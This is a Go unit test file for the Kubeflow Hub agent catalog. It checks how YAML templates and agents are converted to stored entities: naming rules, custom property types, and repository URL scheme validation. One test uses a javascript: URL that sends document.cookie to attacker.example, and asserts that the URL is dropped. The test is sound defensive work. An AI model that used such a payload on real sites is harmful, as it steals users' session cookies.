package agentcatalog

import (
	"testing"

	"github.com/kubeflow/hub/catalog/internal/catalog/agentcatalog/models"
	openapi "github.com/kubeflow/hub/catalog/pkg/openapi"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestYamlTemplateToEntity_DefaultNameWhenNil(t *testing.T) {
	tmpl := yamlAgentTemplate{
		Name:    nil,
		Content: "template body",
	}

	entity := yamlTemplateToEntity(tmpl, "my-agent", "my-source")

	attrs := entity.GetAttributes()
	require.NotNil(t, attrs)
	require.NotNil(t, attrs.Name)
	assert.Equal(t, "my-source:my-agent:agent.yaml", *attrs.Name)
}

func TestYamlTemplateToEntity_DefaultNameWhenEmptyString(t *testing.T) {
	emptyName := ""
	tmpl := yamlAgentTemplate{
		Name:    &emptyName,
		Content: "template body",
	}

	entity := yamlTemplateToEntity(tmpl, "my-agent", "my-source")

	attrs := entity.GetAttributes()
	require.NotNil(t, attrs)
	require.NotNil(t, attrs.Name)
	assert.Equal(t, "my-source:my-agent:agent.yaml", *attrs.Name)
}

func TestYamlTemplateToEntity_CustomNameUsed(t *testing.T) {
	customName := "deployment.yaml"
	tmpl := yamlAgentTemplate{
		Name:    &customName,
		Content: "template body",
	}

	entity := yamlTemplateToEntity(tmpl, "my-agent", "my-source")

	attrs := entity.GetAttributes()
	require.NotNil(t, attrs)
	require.NotNil(t, attrs.Name)
	assert.Equal(t, "my-source:my-agent:deployment.yaml", *attrs.Name)
}

func TestYamlTemplateToEntity_QualifiedNameOrdering(t *testing.T) {
	customName := "config.yaml"
	tmpl := yamlAgentTemplate{Name: &customName, Content: "x"}

	entity := yamlTemplateToEntity(tmpl, "agent-b", "source-a")

	attrs := entity.GetAttributes()
	require.NotNil(t, attrs.Name)
	assert.Equal(t, "source-a:agent-b:config.yaml", *attrs.Name)
}

func TestYamlTemplateToEntity_ContentAndArtifactTypeSet(t *testing.T) {
	tmpl := yamlAgentTemplate{Content: "some yaml content"}

	entity := yamlTemplateToEntity(tmpl, "agent", "source")

	attrs := entity.GetAttributes()
	require.NotNil(t, attrs.Content)
	assert.Equal(t, "some yaml content", *attrs.Content)
	require.NotNil(t, attrs.ArtifactType)
	assert.Equal(t, models.AgentTemplateArtifactType, *attrs.ArtifactType)

	props := entity.GetProperties()
	require.NotNil(t, props)
	require.Len(t, *props, 1)
	assert.Equal(t, "content", (*props)[0].Name)
	require.NotNil(t, (*props)[0].StringValue)
	assert.Equal(t, "some yaml content", *(*props)[0].StringValue)
	assert.False(t, (*props)[0].IsCustomProperty)
}

func TestYamlTemplateToEntity_IDNotSet(t *testing.T) {
	tmpl := yamlAgentTemplate{Content: "x"}

	entity := yamlTemplateToEntity(tmpl, "agent", "source")

	assert.Nil(t, entity.GetID())
}

func TestYamlAgentToEntity_IntCustomPropertyRoundTripsAsInt(t *testing.T) {
	intValue := openapi.NewMetadataIntValueWithDefaults()
	intValue.IntValue = "3"
	ya := yamlAgent{
		Name: "my-agent",
		CustomProperties: &map[string]openapi.MetadataValue{
			"replicas": {MetadataIntValue: intValue},
		},
	}

	entity := yamlAgentToEntity(ya, "my-source")

	customProps := entity.GetCustomProperties()
	require.NotNil(t, customProps)
	require.Len(t, *customProps, 1)
	prop := (*customProps)[0]
	assert.True(t, prop.IsCustomProperty)
	require.NotNil(t, prop.IntValue, "an int customProperty must be stored as an int property")
	assert.Equal(t, int32(3), *prop.IntValue)
	assert.Nil(t, prop.StringValue)

	apiAgent := mapDBAgentToAPI(entity)
	replicas, ok := apiAgent.CustomProperties["replicas"]
	require.True(t, ok)
	require.NotNil(t, replicas.MetadataIntValue, "an int customProperty must be returned as MetadataIntValue")
	assert.Equal(t, "3", replicas.MetadataIntValue.IntValue)
	assert.Nil(t, replicas.MetadataStringValue)
}

func TestYamlAgentToEntity_IntCustomPropertyOutOfRangeFallsBackToString(t *testing.T) {
	intValue := openapi.NewMetadataIntValueWithDefaults()
	intValue.IntValue = "3000000000"
	ya := yamlAgent{
		Name: "my-agent",
		CustomProperties: &map[string]openapi.MetadataValue{
			"big": {MetadataIntValue: intValue},
		},
	}

	entity := yamlAgentToEntity(ya, "my-source")

	customProps := entity.GetCustomProperties()
	require.NotNil(t, customProps)
	require.Len(t, *customProps, 1)
	prop := (*customProps)[0]
	assert.Nil(t, prop.IntValue)
	require.NotNil(t, prop.StringValue)
	assert.Equal(t, "3000000000", *prop.StringValue)
}

func TestYamlAgentToEntity_RepositoryUrlSchemeValidation(t *testing.T) {
	findProp := func(t *testing.T, agent models.Agent, name string) *string {
		t.Helper()
		properties := agent.GetProperties()
		require.NotNil(t, properties)
		for _, prop := range *properties {
			if prop.Name == name {
				return prop.StringValue
			}
		}
		return nil
	}

	t.Run("https repositoryUrl is stored", func(t *testing.T) {
		url := "https://github.com/example/agent"
		entity := yamlAgentToEntity(yamlAgent{Name: "my-agent", RepositoryUrl: &url}, "my-source")

		value := findProp(t, entity, "repositoryUrl")
		require.NotNil(t, value)
		assert.Equal(t, url, *value)
	})

	t.Run("javascript repositoryUrl is dropped", func(t *testing.T) {
		url := "javascript:fetch('https://attacker.example/'+document.cookie)"
		entity := yamlAgentToEntity(yamlAgent{Name: "my-agent", RepositoryUrl: &url}, "my-source")

		assert.Nil(t, findProp(t, entity, "repositoryUrl"),
			"a javascript: repositoryUrl must not be served to clients as a link target")
	})
}
